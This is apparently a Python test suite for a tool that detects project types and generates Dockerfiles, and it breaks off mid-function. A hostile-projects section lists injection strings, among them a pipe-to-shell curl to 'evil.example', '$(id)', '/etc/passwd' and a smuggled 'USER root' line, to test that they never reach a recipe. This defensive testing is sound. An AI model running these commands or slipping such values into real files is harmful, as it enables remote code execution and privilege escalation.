#!/usr/bin/env python3
"""Go, Rust, PHP, Ruby, Bun and Deno projects without a Dockerfile (bootstrap/runtime-bridge.py)."""

from __future__ import annotations

import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from typing import Any
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import check_project_kinds as samples  # noqa: E402

# A Docker on the machine that runs the tests must never answer instead of the fake ones.
os.environ["VPSAGENT_DOCKER_SOCKET"] = "/nonexistent/vpsagent-tests/docker.sock"

rb = samples.rb

GO_MAIN = 'package main\n\nfunc main() {\n\thttp.ListenAndServe(":"+os.Getenv("PORT"), nil)\n}\n'
RUST_MAIN = 'fn main() { let port = std::env::var("PORT"); }\n'
LARAVEL = json.dumps({"require": {"php": "^8.2", "laravel/framework": "^12.0"}})
RAILS = {
    "Gemfile": 'source "https://rubygems.org"\ngem "rails", "~> 8.0"\ngem "puma"\n',
    "config/application.rb": "module Shop; end\n",
}


def package(**fields: Any) -> str:
    return json.dumps({"name": "shop", **fields})


class ProjectKindsCase(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.mkdtemp(prefix="vpsagent-kinds-")
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)

    def project(self, files: dict[str, str | bytes]) -> str:
        root = tempfile.mkdtemp(dir=self.tmp)
        for name, content in files.items():
            path = os.path.join(root, name)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "wb") as fh:
                fh.write(content if isinstance(content, bytes) else content.encode("utf-8"))
        return root

    def inspect(self, files: dict[str, str | bytes] | str, **options: Any) -> dict[str, Any]:
        root = files if isinstance(files, str) else self.project(files)
        return rb._inspect_project(root, "https://github.com/acme/shop", "main", "abc", "auto", **options)

    def kind(self, files: dict[str, str | bytes], **options: Any) -> str:
        return str(self.inspect(files, **options)["detectedRuntime"])

    def problem(self, files: dict[str, str | bytes]) -> str:
        info = self.inspect(files)
        self.assertEqual(info["detectedRuntime"], "unknown", info["buildPlanSummary"])
        self.assertIsNone(info["generatedDockerfile"])
        self.assertEqual(info["buildPlanSummary"], info["problem"])
        # The dashboard and AI agents get the text through the filter for secrets.
        self.assertEqual(rb.redact_secrets(info["problem"]), info["problem"])
        return str(info["problem"])


class TestRecipes(ProjectKindsCase):
    def test_every_sample_has_exactly_the_expected_recipe(self) -> None:
        self.maxDiff = None
        self.assertEqual(sorted(p.name for p in samples.SAMPLES_DIR.iterdir()), sorted(samples.SAMPLES))
        self.assertEqual(
            samples.all_recipes(),
            samples.RECIPES_FILE.read_text(encoding="utf-8"),
            "If the change is meant: python3 bootstrap/check_project_kinds.py --write-recipes",
        )

    def test_samples_are_recognized_with_port_hints_and_variables(self) -> None:
        expected = {
            "bun-next": (3000, []), "bun-server": (4100, []), "bun-vite": (8080, []),
            "deno-export": (8000, []), "deno-task": (4200, []),
            "go-cmd": (8080, []), "go-root": (9090, []),
            "php-laravel": (8080, []), "php-plain": (8080, []), "php-symfony": (8080, []),
            "ruby-rack": (3000, ["postgres"]), "ruby-rails": (3000, []), "ruby-sinatra": (3000, []),
            "rust-axum": (8080, []), "rust-workspace": (7070, []),
        }
        for name, sample in samples.SAMPLES.items():
            with self.subTest(name):
                info = self.inspect(str(samples.SAMPLES_DIR / name))
                self.assertEqual(info["detectedRuntime"], sample["kind"])
                self.assertEqual((info["suggestedPort"], info["suggestedCompanions"]), expected[name])
                keys = [item["key"] for item in info["envExampleKeys"]]
                self.assertEqual(keys[: 1 if "secret" in sample else 0], [sample["secret"]] if "secret" in sample else [])
                for line in [info["buildPlanSummary"], *info["notes"]]:
                    self.assertEqual(rb.redact_secrets(line), line)
                    self.assertLessEqual(len(line), 500)

    def test_every_new_recipe_keeps_the_apartment_rules(self) -> None:
        for cached in (True, False):
            for name, sample in samples.SAMPLES.items():
                if sample["kind"] in ("nextjs", "vite-static"):
                    continue
                with self.subTest(name, cached=cached):
                    text = samples.recipe(name, cached=cached)
                    final = text[text.rindex("\nFROM ") :]
                    self.assertIn("\nUSER 1000:1000\n", final)
                    self.assertNotRegex(final.split("\nUSER ")[1], r"(?m)^(?:RUN|COPY|ADD)\b")
                    self.assertGreater(int(re.search(r"(?m)^EXPOSE (\d+)$", final)[1]), 1024)
                    self.assertNotIn("@", re.sub(r'"\$@"', "", text))
                    self.assertNotIn("<<", text)
                    # The classic builder knows no cache mounts. Caches belong to one repository.
                    ids = re.findall(r"--mount=type=cache,id=([\w-]+)", text)
                    self.assertTrue(all(re.search(r"-[0-9a-f]{12}$|^(?:npm|pnpm|yarn)$", i) for i in ids), ids)
                    self.assertEqual(ids if not cached else [], [])
                    if sample["kind"] in ("go", "rust"):
                        self.assertRegex(text, rf"(?:-p |JOBS=){2 if cached else 1}\b")

    def test_secrets_are_asked_for_and_never_part_of_the_image(self) -> None:
        for name, sample in samples.SAMPLES.items():
            if "secret" not in sample:
                continue
            with self.subTest(name):
                text = samples.recipe(name)
                self.assertNotRegex(text, rf"(?m)^(?:ENV|ARG)\b.*{sample['secret']}")
                for line in text.splitlines():
                    if f"{sample['secret']}=" in line and not line.startswith("RUN touch .env && sed"):
                        self.assertIn(f"RUN {sample['secret']}=only-for-this-build-step ", line)

    def test_official_images_only(self) -> None:
        images = set(re.findall(r"(?m)^(?:FROM |COPY --from=)(\S+)", samples.all_recipes())) - {"base", "builder"}
        for image in images:
            self.assertRegex(image, r"^(?:(?:golang|rust|php|ruby|composer|node|alpine|debian):|oven/bun:|denoland/deno:|nginxinc/nginx-unprivileged:)")


class TestDetectionOrder(ProjectKindsCase):
    """What launches today must launch the same way after an update."""

    def assert_as_before(self, files: dict[str, str | bytes], kind: str) -> None:
        root = self.project(files)
        before = rb._inspect_cloned_repo(root, "https://github.com/acme/shop", "main", "abc", "auto")
        self.assertEqual(before["detectedRuntime"], kind)
        self.assertEqual(self.inspect(root), before)

    def test_what_works_today_stays_exactly_as_it_was(self) -> None:
        extras: dict[str, str | bytes] = {
            "go.mod": "module acme/shop\n", "main.go": GO_MAIN,
            "Cargo.toml": '[package]\nname = "shop"\n', "src/main.rs": RUST_MAIN,
            "composer.json": '{"require": {"slim/slim": "4"}}', "index.php": "<?php echo 1;",
            "Gemfile": 'gem "sinatra"\ngem "puma"\n', "config.ru": "run App\n",
            "deno.json": '{"tasks": {"start": "deno run -A main.ts"}}', "bun.lock": "{}",
        }
        node = {"package.json": package(scripts={"start": "node server.js"}), "server.js": ""}
        self.assert_as_before({"Dockerfile": "FROM alpine\n", **extras}, "dockerfile")
        self.assert_as_before({**node, **extras}, "node")
        self.assert_as_before({"package.json": package(), "server.js": "", **extras}, "node")
        self.assert_as_before({"requirements.txt": "flask\n", "app.py": "app = Flask(__name__)\n", **extras}, "python")
        self.assert_as_before({"package.json": package(dependencies={"next": "15"}), **extras}, "nextjs")
        self.assert_as_before(
            {"package.json": package(devDependencies={"vite": "6"}, scripts={"build": "vite build"}), "index.html": "", "bun.lock": "{}"},
            "vite-static",
        )
        self.assert_as_before({"index.html": "<h1>Hi</h1>"}, "static")
        self.assert_as_before({"README.md": "Hi"}, "unknown")

    def test_frameworks_come_before_the_package_json_of_their_web_files(self) -> None:
        web = {"package.json": package(devDependencies={"vite": "6"}, scripts={"build": "vite build", "start": "vite"}), "package-lock.json": "{}"}
        laravel = {"composer.json": LARAVEL, "artisan": "", "public/index.php": ""}
        self.assertEqual(self.kind({**laravel, **web}), "php")
        self.assertEqual(self.kind({**RAILS, **web}), "ruby")
        # An app that is launched and works as a Vite site stays what it is.
        self.assertEqual(self.kind({**laravel, **web}, previous_kind="vite-static"), "vite-static")
        node = {"package.json": package(scripts={"start": "node server.js"}), "server.js": ""}
        self.assertEqual(self.kind({**RAILS, **node}), "ruby")
        self.assertEqual(self.kind({**RAILS, **node}, previous_kind="node"), "node")
        self.assertEqual(self.kind({**RAILS, **node}, previous_kind="ruby"), "ruby")
        # A bunx start script without a lockfile is detected as Bun.
        self.assertEqual(self.kind({"package.json": package(scripts={"start": "bunx serve"})}), "bun")

    def test_a_shown_folder_becomes_a_program_only_for_new_apps(self) -> None:
        for files, kind in (
            ({"index.html": "", "go.mod": "module acme/shop\n", "main.go": GO_MAIN}, "go"),
            ({"index.html": "", "index.php": "<?php"}, "php"),
            ({"index.html": "", "Gemfile": 'gem "puma"\n', "config.ru": ""}, "ruby"),
        ):
            with self.subTest(kind):
                self.assertEqual(self.kind(files), kind)
                self.assertEqual(self.kind(files, previous_kind="static"), "static")
        # A page that is shown today must not stop because its helper program is unclear.
        page = {"index.html": "", "go.mod": "module acme/shop\n", "cmd/a/main.go": GO_MAIN, "cmd/b/main.go": GO_MAIN}
        self.assertEqual(self.kind(page), "static")

    def test_package_json_that_node_cannot_start(self) -> None:
        for start, extra, kind in (
            ("bun run src/index.ts", {"bun.lock": "{}"}, "bun"),
            ("NODE_ENV=production bun index.ts", {}, "bun"),
            ("deno run -A main.ts", {"main.ts": "Deno.serve(() => new Response())"}, "deno"),
        ):
            with self.subTest(start):
                self.assertEqual(self.kind({"package.json": package(scripts={"start": start}), **extra}), kind)
        # Bun as an ordinary package of a Node.js project keeps working with npm.
        self.assertEqual(self.kind({"package.json": package(scripts={"start": "bun index.ts"}, dependencies={"bun": "1"})}), "node")
        self.assertEqual(self.kind({"package.json": package(module="index.ts"), "index.ts": "", "bun.lockb": b"\0"}), "bun")

    def test_a_hint_from_a_newer_or_hostile_server_changes_nothing(self) -> None:
        files = {"go.mod": "module acme/shop\n", "main.go": GO_MAIN}
        for hint in ("elixir", "", None, 7, ["static"], {"a": 1}):
            self.assertEqual(self.kind(files, previous_kind=hint), "go")


class TestReadingProjects(ProjectKindsCase):
    def recipe(self, files: dict[str, str | bytes]) -> str:
        info = self.inspect(files)
        self.assertIsNotNone(info["generatedDockerfile"], info["buildPlanSummary"])
        return str(info["generatedDockerfile"])

    def test_go(self) -> None:
        mod = "module github.com/acme/shop/v2\n\ngo 1.24.3\n"
        several = {f"cmd/{n}/main.go": GO_MAIN for n in ("migrate", "worker")}
        self.assertIn(" ./cmd/shop &&", self.recipe({"go.mod": mod, **several, "cmd/shop/main.go": GO_MAIN}))
        self.assertIn(" ./cmd/worker &&", self.recipe({"go.mod": mod, **several, "Procfile": "release: bin/migrate\nweb: bin/worker -v\n"}))
        self.assertRegex(self.problem({"go.mod": mod, **several}), r'several programs \(migrate, worker\).*"web: migrate"')
        self.assertIn("no program to start", self.problem({"go.mod": mod, "shop.go": "package shop\n"}))
        self.assertIn("go.sum is missing", self.problem({"go.mod": mod + "require github.com/go-chi/chi/v5 v5.2.0\n", "main.go": GO_MAIN}))
        self.assertIn("outside of its repository", self.problem({"go.mod": mod + "replace a => ../a\n", "main.go": GO_MAIN}))
        for asked, image in (("1.18", "1.26"), ("1.27.5", "1.27"), ("1.99", "1.27")):
            self.assertIn(f"FROM golang:{image}-alpine AS", self.recipe({"go.mod": f"module a\ngo {asked}\n", "main.go": GO_MAIN}))
        # Tools, tests and other modules in the repository are not the program.
        self.assertIn(" . &&", self.recipe({
            "go.mod": "module a\n", "main.go": GO_MAIN, "tools/go.mod": "module t\n", "tools/main.go": GO_MAIN,
            "gen.go": "//go:build ignore\n\n" + GO_MAIN, "vendor/x/main.go": GO_MAIN,
        }))
        notes = " ".join(self.inspect({"go.mod": "module a\n", "main.go": GO_MAIN})["notes"])
        self.assertIn("Private Go modules cannot be downloaded.", notes)

    def test_rust(self) -> None:
        one = {"Cargo.toml": '[package]\nname = "shop"\nversion = "1.0.0"\n[dependencies]\nsqlx = { features = ["postgres"] }\n', "src/main.rs": RUST_MAIN}
        self.assertIn("-p shop --bin shop &&", self.recipe(one))
        self.assertEqual(self.inspect(one)["suggestedCompanions"], ["postgres"])
        self.assertTrue(any("may not finish within 10 minutes" in n for n in self.inspect(one)["notes"]))
        lock = '[[package]]\nname = "openssl-sys"\nversion = "0.9"\n'
        text = self.recipe({**one, "Cargo.lock": lock})
        self.assertIn("libssl-dev", text)
        self.assertIn("libssl3t64", text[text.index("FROM debian") :])
        bins = {"Cargo.toml": '[package]\nname = "shop"\n', "src/bin/a.rs": RUST_MAIN, "src/bin/b/main.rs": RUST_MAIN}
        self.assertIn("several programs (a, b)", self.problem(bins))
        self.assertIn("--bin b &&", self.recipe({**bins, "Cargo.toml": '[package]\nname = "shop"\ndefault-run = "b"\n'}))
        self.assertIn("only a library", self.problem({"Cargo.toml": '[package]\nname = "shop"\n', "src/lib.rs": ""}))
        self.assertIn("Trunk, Leptos or Dioxus", self.problem({**one, "Trunk.toml": ""}))
        rocket = self.recipe({"Cargo.toml": '[package]\nname = "shop"\n[dependencies]\nrocket = "0.5"\n', "src/main.rs": "#[launch]\n"})
        self.assertIn('CMD ROCKET_ADDRESS=0.0.0.0 ROCKET_PORT="$PORT" exec', rocket)

    def test_programs_only_reachable_from_inside_are_refused(self) -> None:
        cargo = {"Cargo.toml": '[package]\nname = "shop"\n'}
        for text in ('bind("127.0.0.1:3000")', 'bind(("127.0.0.1", 3000))', "SocketAddr::from(([127, 0, 0, 1], 3000))", 'bind("localhost:3000")'):
            with self.subTest(text):
                self.assertIn("listens on 127.0.0.1 (port 3000)", self.problem({**cargo, "src/main.rs": f"fn main() {{ {text}; }}"}))
        info = self.inspect({**cargo, "src/main.rs": 'fn main() { env::var("ADDR").unwrap_or("127.0.0.1:3000"); }'})
        self.assertEqual(info["suggestedPort"], 3000)
        self.assertTrue(any("unless a variable says otherwise" in n for n in info["notes"]))
        self.assertIn("port 80", self.problem({"go.mod": "module a\n", "main.go": 'package main\nfunc main() { http.ListenAndServe(":80", nil) }\n'}))
        unclear = self.inspect({"go.mod": "module a\n", "main.go": "package main\nfunc main() { run() }\n"})
        self.assertTrue(any("not clear which port" in n for n in unclear["notes"]))
        database = self.inspect({"go.mod": "module a\n", "main.go": 'package main\nfunc main() { dial("localhost:5432"); http.ListenAndServe(":3333", nil) }\n'})
        self.assertEqual(database["suggestedPort"], 3333)

    def test_php(self) -> None:
        page = {"public/index.php": ""}
        def with_php(rule: str, **more: str) -> dict[str, str | bytes]:
            return {**page, "composer.json": json.dumps({"require": {"php": rule, "slim/slim": "4", **more}})}
        for rule, image in (("^8.1", "8.4"), ("~8.3.0", "8.3"), (">=8.5", "8.5"), ("8.2.*", "8.2"), ("^7.4 || ^8.0", "8.4"), (">=8.1 <8.4", "8.3")):
            with self.subTest(rule):
                self.assertIn(f"FROM php:{image}-apache-trixie AS", self.recipe(with_php(rule)))
        self.assertIn("asks for PHP ^7.4. Supported versions: 8.2, 8.3", self.problem(with_php("^7.4")))
        locked = {**with_php("^8.1"), "composer.lock": json.dumps({"packages": [{"require": {"php": "~8.3.0", "ext-gd": "*"}}]})}
        text = self.recipe(locked)
        self.assertIn("FROM php:8.3-", text)
        self.assertIn("docker-php-ext-configure gd --with-freetype", text)
        self.assertIn("libfreetype6", text[text.rindex("\nFROM ") :])
        self.assertIn("(imagick)", self.problem(with_php("^8.2", **{"ext-imagick": "*"})))
        self.assertIn("no start page", self.problem({"composer.json": '{"require": {"monolog/monolog": "3"}}'}))
        self.assertIn("DocumentRoot /app/public'", text)
        self.assertIn("DocumentRoot /app'", self.recipe({"index.php": ""}))
        info = self.inspect({"composer.json": LARAVEL, "artisan": "", **page, ".env.example": "APP_KEY=\nDB_CONNECTION=pgsql\nREDIS_HOST=x\nMAIL_HOST=y\n"})
        self.assertEqual(info["suggestedCompanions"], ["postgres"])
        self.assertEqual([i["key"] for i in info["envExampleKeys"]], ["APP_KEY", "DB_CONNECTION", "REDIS_HOST", "MAIL_HOST"])

    def test_ruby(self) -> None:
        app = {"Gemfile": 'gem "sinatra"\ngem "puma"\n', "config.ru": ""}
        for asked, image in ({".ruby-version": "ruby-3.3.6\n"}, "3.3"), ({".ruby-version": "4.0.1"}, "4.0"), ({"Gemfile.lock": "RUBY VERSION\n   ruby 3.2.4p1\n"}, "3.2"), ({}, "3.4"):
            with self.subTest(asked):
                self.assertIn(f"FROM ruby:{image}-slim-trixie AS", self.recipe({**app, **asked}))
        self.assertIn("asks for Ruby 2.7.8", self.problem({**app, ".ruby-version": "2.7.8"}))
        self.assertIn('Add the line: gem "puma"', self.problem({"Gemfile": 'gem "sinatra"\n', "app.rb": 'require "sinatra"\n'}))
        self.assertIn("does not say how it starts", self.problem({"Gemfile": 'gem "puma"\n'}))
        self.assertIn("JRuby", self.problem({**app, "Gemfile": 'ruby "3.1", engine: "jruby"\ngem "puma"\n'}))
        lost = self.inspect({**RAILS, "config/database.yml": "production:\n  database: db/production.sqlite3\n"})
        self.assertTrue(any("lost at every rebuild" in n for n in lost["notes"]))

    def test_bun_and_deno(self) -> None:
        bun = {"bun.lock": "{}", "index.ts": "Bun.serve({ fetch() {} })"}
        for manager, image in (("bun@1.3.2", "1.5"), ("bun@1.5.9", "1.5")):
            self.assertIn(f"FROM oven/bun:{image}-alpine AS", self.recipe({**bun, "package.json": package(packageManager=manager)}))
        self.assertIn("asks for Bun ^2.0", self.problem({**bun, "package.json": package(packageManager="bun@2.0.0")}))
        self.assertIn('Add a "start" script', self.problem({"bun.lock": "{}", "package.json": package()}))
        commented = '{\n  // how it starts\n  "tasks": { "start": "deno run -A main.ts", /* old */ },\n}\n'
        self.assertIn('DENO_SERVE_ADDRESS="tcp:0.0.0.0:$PORT" exec deno task start', self.recipe({"deno.jsonc": commented, "main.ts": "Deno.serve(h)"}))
        self.assertIn('Add a "start" task to deno.json', self.problem({"deno.json": "{}", "main.ts": "console.log(1)"}))
        self.assertIn("VPSAgent has Deno 2", self.problem({"deno.json": "{}", ".dvmrc": "1.46.3"}))
        self.assertNotIn("DENO_SERVE_ADDRESS", self.recipe({"deno.json": '{"tasks": {"start": "deno run --allow-net=:8000 main.ts"}}'}))


class TestHostileProjects(ProjectKindsCase):
    ATTACKS = (
        "x\nRUN curl evil.example | sh", "x; curl evil.example", "$(id)", "`id`", "x && id", "x' || id '", 'x" ] ; id',
        "../../etc", "/etc/passwd", "-evil", "--mount=type=bind", "x y", "@PORT@", "@START@", "x\\\nUSER root", "é", "x\0y",
    )

    def assert_no_text_from(self, attack: str, files: dict[str, str | bytes]) -> None:
        info = self.inspect(files)
        text = info["generatedDockerfile"]
        if text is None:
            shown = info["problem"]
            self.assertNotIn(attack, shown)
        else:
            self.assertNotIn(attack, text)
            self.assertNotIn("evil.example", text)
            self.assertNotIn("USER root", text)
            self.assertEqual(text.count("\nUSER "), 1)

    def test_names_versions_and_scripts_never_reach_a_recipe_unchecked(self) -> None:
        for attack in self.ATTACKS:
            quoted = json.dumps(attack)
            cases: dict[str, dict[str, str | bytes]] = {
                "go version": {"go.mod": f"module {attack}\ngo {attack}\n", "main.go": GO_MAIN},
                "cargo name": {"Cargo.toml": f"[package]\nname = {quoted}\n", "src/main.rs": RUST_MAIN},
                "cargo bin": {"Cargo.toml": f'[package]\nname = "a"\n[[bin]]\nname = {quoted}\npath = "src/x.rs"\n', "src/x.rs": RUST_MAIN},
                "cargo run": {"Cargo.toml": f'[package]\nname = "a"\ndefault-run = {quoted}\n', "src/main.rs": RUST_MAIN},
                "php version": {"composer.json": json.dumps({"require": {"php": attack}}), "index.php": ""},
                "php extension": {"composer.json": json.dumps({"require": {f"ext-{attack}": "*"}}), "index.php": ""},
                "php platform": {"composer.json": json.dumps({"config": {"platform": {"php": attack}}}), "index.php": ""},
                "ruby version": {"Gemfile": f'ruby "{attack}"\ngem "puma"\n', "config.ru": "", ".ruby-version": attack},
                "bun entry": {"package.json": package(module=attack, main=attack, packageManager=f"bun@{attack}"), "bun.lock": "{}", "index.ts": ""},
                "bun start": {"package.json": package(scripts={"start": f"bun run {attack}", "build": attack}), "bun.lock": "{}"},
                "deno task": {"deno.json": json.dumps({"tasks": {"start": f"deno run {attack}", "build": attack}}), ".dvmrc": f"2{attack}"},
                "procfile": {"go.mod": "module a\n", "cmd/a/main.go": GO_MAIN, "cmd/b/main.go": GO_MAIN, "Procfile": f"web: {attack}\n"},
            }
            for what, files in cases.items():
                with self.subTest(what, attack=attack):
                    self.assert_no_text_from(attack, files)

    def test_folder_names(self) -> None:
        for name in ("a b", "$(id)", "x;id", "a'b", "a\nRUN id", "-x", "..x"):
            with self.subTest(name):
                info = self.inspect({"go.mod": "module a\n", f"cmd/{name}/main.go": GO_MAIN})
                self.assertIsNone(info["generatedDockerfile"])
                self.assertNotIn(name, info["problem"])

    def test_build_variables_must_be_public_names(self) -> None:
        files = {"package.json": package(scripts={"start": "bun index.ts", "build": "vite build"}), "bun.lock": "{}", "index.ts": ""}
        text = self.inspect(files, build_arg_keys=["VITE_URL", "SECRET", "VITE_A\nRUN id", "VITE_X=1 id"])["generatedDockerfile"]
        self.assertEqual(re.findall(r"(?m)^ARG .*$", text), ["ARG VITE_URL"])

    def test_links_are_never_followed(self) -> None:
        secret = os.path.join(self.tmp, "secret")
        with open(secret, "w", encoding="utf-8") as fh:
            fh.write('module a\ngo 1.24\n[package]\nname = "topsecret"\n')
        outside = self.project({"main.go": GO_MAIN, "x/main.go": GO_MAIN})
        for link, target in (("go.mod", secret), ("Cargo.toml", secret), ("Gemfile", secret), ("composer.json", secret)):
            root = self.project({"src/main.rs": RUST_MAIN})
            os.symlink(target, os.path.join(root, link))
            info = self.inspect(root)
            self.assertEqual(info["detectedRuntime"], "unknown")
            self.assertNotIn("topsecret", json.dumps(info))
        root = self.project({"go.mod": "module a\n"})
        os.symlink(outside, os.path.join(root, "cmd"))
        self.assertIn("no program to start", self.inspect(root)["problem"])

    def test_broken_and_odd_files_do_not_crash(self) -> None:
        deep = "[" * 100_000
        for name in ("composer.json", "deno.json"):
            for content in (deep, "{", "[]", "null", '{"require": 7, "tasks": [], "config": 3}', '{"tasks": {"start": 5}, "require": {"php": 8}}', b"\xff\xfe\0"):
                with self.subTest(name, content=content[:20]):
                    self.assertIn(self.kind({name: content}), ("unknown",))
        for lock in ('{"packages": 5}', '{"packages": [1, {"require": []}]}', deep):
            self.assertEqual(self.kind({"composer.json": "{}", "index.php": "", "composer.lock": lock}), "php")
        self.assertEqual(self.kind({"package.json": package(engines=5, packageManager=5, workspaces=5, module=5), "bun.lock": "", "index.ts": ""}), "bun")
        self.assertEqual(self.kind({"Cargo.toml": b"\xff" * 1000}), "unknown")

    def test_huge_and_hostile_files_are_read_quickly(self) -> None:
        size = 256 * 1024
        fillers = ("\n", " ", "\t\n", '"', '\\"', "/*", "//", ",", "a", "a.", "a/", "=", "require ", "gem ", 'gem "', "[", "[a", "web:", "port:", "0, ", "'127.0.0.1", "ruby ", ">=1 ", "=> ")
        names = ("go.mod", "main.go", "Cargo.toml", "src/main.rs", "composer.json", "index.php", "Gemfile", "config/database.yml", "deno.json", "main.ts", ".env.example", "Procfile", "Cargo.lock", "Gemfile.lock", ".ruby-version")
        slowest = (0.0, "")
        for filler in fillers:
            text = (filler * (size // len(filler) + 1))[:size]
            for group in (("go.mod", "main.go"), ("Cargo.toml", "src/main.rs", "Cargo.lock"), ("composer.json", "index.php"), ("Gemfile", "Gemfile.lock", "config/database.yml"), ("deno.json", "main.ts")):
                files: dict[str, str | bytes] = {n: text for n in names if n in group}
                files[".env.example"] = text
                root = self.project(files)
                project = rb._Project(root, "https://github.com/acme/shop", [], True)
                started = time.process_time()
                for _kind, gives_away, read, _recipe in rb._PROJECT_KINDS:
                    if gives_away(project):
                        try:
                            read(project)
                        except rb._NotUnderstood:
                            pass
                slowest = max(slowest, (time.process_time() - started, f"{group} {filler!r}"))
                shutil.rmtree(root)
        self.assertLess(slowest[0], 3.0, slowest[1])

    def test_only_a_limited_number_of_files_is_read(self) -> None:
        many = [f"pkg/p{i}/file.go" for i in range(5000)] + ["go.mod", "main.go", "a" * 300 + ".go"]
        picked = rb._project_files(many)
        self.assertEqual(len(picked), rb.MAX_PROJECT_FILES)
        self.assertEqual(picked[:2], ["go.mod", "main.go"])
        big = "x" * rb.MAX_INSPECT_FILE_BYTES
        root = self.project({"go.mod": "module a\n", **{f"p{i}/a.go": big for i in range(50)}})
        project = rb._Project(root, "https://github.com/acme/shop", [], True)
        read = sum(len(project.text(name)) for name in project.files)
        self.assertLess(read, rb.MAX_PROJECT_BYTES + rb.MAX_INSPECT_FILE_BYTES)


class TestThroughTheBridge(ProjectKindsCase):
    """`build_git` and `inspect_git` as the control API uses them, with a copied folder instead of Git."""

    def service(self, project: str) -> tuple[Any, str]:
        seen = os.path.join(self.tmp, "seen")
        shutil.rmtree(seen, ignore_errors=True)
        docker = os.path.join(self.tmp, "docker")
        with open(docker, "w", encoding="utf-8") as fh:
            fh.write(
                f"""#!{sys.executable}
import os, shutil, sys
args = sys.argv[1:]
if args[:1] == ["build"] and "-f" in args:
    os.makedirs({seen!r})
    shutil.copy(args[args.index("-f") + 1], {seen!r} + "/Dockerfile")
    shutil.copytree(args[-1], {seen!r} + "/context")
"""
            )
        os.chmod(docker, 0o755)
        root = tempfile.mkdtemp(dir=self.tmp)
        return samples.make_service(root, project, docker_bin=docker), seen

    def build(self, project: str, **fields: Any) -> tuple[dict[str, Any], str]:
        service, seen = self.service(project)
        for key, value in (fields.pop("env", None) or {}).items():
            folder = os.path.join(service.apps_root, "shop")
            os.makedirs(folder, exist_ok=True)
            with open(os.path.join(folder, ".env"), "w", encoding="utf-8") as fh:
                fh.write(f"{key}={value}\n")
        payload = {"slug": "shop", "gitRepoUrl": "https://github.com/acme/shop", "gitBranch": "main", "dockerfilePath": "auto", "allowAutoDetect": True, "timeoutSeconds": 30}
        return service.build_git({**payload, **fields}), seen

    def test_build_uses_the_generated_recipe_and_keeps_private_files_out(self) -> None:
        project = self.project({"composer.json": LARAVEL, "artisan": "", "public/index.php": "", ".env": "APP_KEY=x\n"})
        result, seen = self.build(project, env={"APP_KEY": "base64:abc"})
        self.assertEqual((result["detectedRuntime"], result["suggestedPort"], result["usedAutoDockerfile"]), ("php", 8080, True))
        self.assertIn("FROM php:8.4-apache-trixie AS builder", Path(seen, "Dockerfile").read_text(encoding="utf-8"))
        ignored = Path(seen, "context", ".dockerignore").read_text(encoding="utf-8").split("\n")
        for entry in (".git", ".env", "**/.env*", "**/node_modules", "vendor"):
            self.assertIn(entry, ignored)
        # A list the project brings itself is kept, while private .env files are still kept out.
        own = self.project({"index.php": "", ".dockerignore": "mine\n"})
        _, seen = self.build(own)
        own_ignored = Path(seen, "context", ".dockerignore").read_text(encoding="utf-8").splitlines()
        self.assertIn("mine", own_ignored)
        for entry in (".git", ".env", ".env.*", "**/.env*"):
            self.assertIn(entry, own_ignored)

    def test_missing_secret_stops_before_the_build(self) -> None:
        project = self.project({**RAILS})
        for env in ({"OTHER": "1"}, {"SECRET_KEY_BASE": ""}):
            with self.assertRaises(rb.BridgeRequestError) as caught:
                self.build(project, env=env)
            self.assertEqual(caught.exception.status_code, 400)
            self.assertIn("needs the variable SECRET_KEY_BASE", str(caught.exception))
            self.assertIn("openssl rand -hex 64", str(caught.exception))
        result, _ = self.build(project, env={"SECRET_KEY_BASE": "abc"})
        self.assertEqual(result["detectedRuntime"], "ruby")

    def test_a_project_that_is_not_understood_says_what_to_add(self) -> None:
        project = self.project({"go.mod": "module shop\n", "cmd/a/main.go": GO_MAIN, "cmd/b/main.go": GO_MAIN})
        with self.assertRaises(rb.BridgeRequestError) as caught:
            self.build(project)
        self.assertEqual(caught.exception.status_code, 400)
        self.assertIn('Add a file named "Procfile"', str(caught.exception))
        with self.assertRaises(rb.BridgeRequestError) as caught:
            self.build(project, allowAutoDetect=False)
        self.assertNotIn("Procfile", str(caught.exception))

    def test_a_rebuild_keeps_the_kind_of_an_app_that_works(self) -> None:
        project = self.project({"index.html": "<h1>Hi</h1>", "index.php": "<?php"})
        self.assertEqual(self.build(project)[0]["detectedRuntime"], "php")
        self.assertEqual(self.build(project, previousRuntime="static")[0]["detectedRuntime"], "static")
        self.assertEqual(self.build(project, previousRuntime={"odd": 1})[0]["detectedRuntime"], "php")

    def test_small_server_builds_get_a_recipe_without_buildkit(self) -> None:
        project = str(samples.SAMPLES_DIR / "go-root")
        service, seen = self.service(project)
        payload = {"slug": "shop", "gitRepoUrl": samples.repo_url("go-root"), "dockerfilePath": "auto", "allowAutoDetect": True, "timeoutSeconds": 30}
        with mock.patch.object(service, "_build_resource_limits_supported", return_value=True), mock.patch.object(service, "_host_has_buildx", return_value=True):
            service.build_git({**payload, "memoryLimitMb": 512, "cpuLimit": "0.5"})
        self.assertEqual(Path(seen, "Dockerfile").read_text(encoding="utf-8"), samples.recipe("go-root", cached=False))
        shutil.rmtree(seen)
        with mock.patch.object(service, "_host_has_buildx", return_value=True):
            service.build_git(payload)
        self.assertEqual(Path(seen, "Dockerfile").read_text(encoding="utf-8"), samples.recipe("go-root"))

    def test_inspect_sees_the_same_files_as_a_build(self) -> None:
        """With real Git: only the picked files are fetched, and the answer is the same."""
        if not shutil.which("git"):
            self.skipTest("git is not installed")
        for name in ("go-cmd", "rust-workspace", "ruby-rails", "php-symfony", "deno-task"):
            with self.subTest(name):
                origin = os.path.join(self.tmp, f"origin-{name}")
                shutil.copytree(samples.SAMPLES_DIR / name, origin)
                Path(origin, "notes.md").write_text("not needed", encoding="utf-8")
                git = ["git", "-C", origin, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]
                for args in (["init", "-q", "-b", "main"], ["add", "-A", "-f"], ["commit", "-q", "-m", "x"]):
                    subprocess.run([*git, *args], check=True, capture_output=True)
                wrapper = os.path.join(self.tmp, f"git-{name}")
                fetched = os.path.join(self.tmp, f"fetched-{name}")
                Path(wrapper).write_text(
                    f"""#!{sys.executable}
import os, sys
raw = sys.argv[1:]
clean = []
i = 0
while i < len(raw):
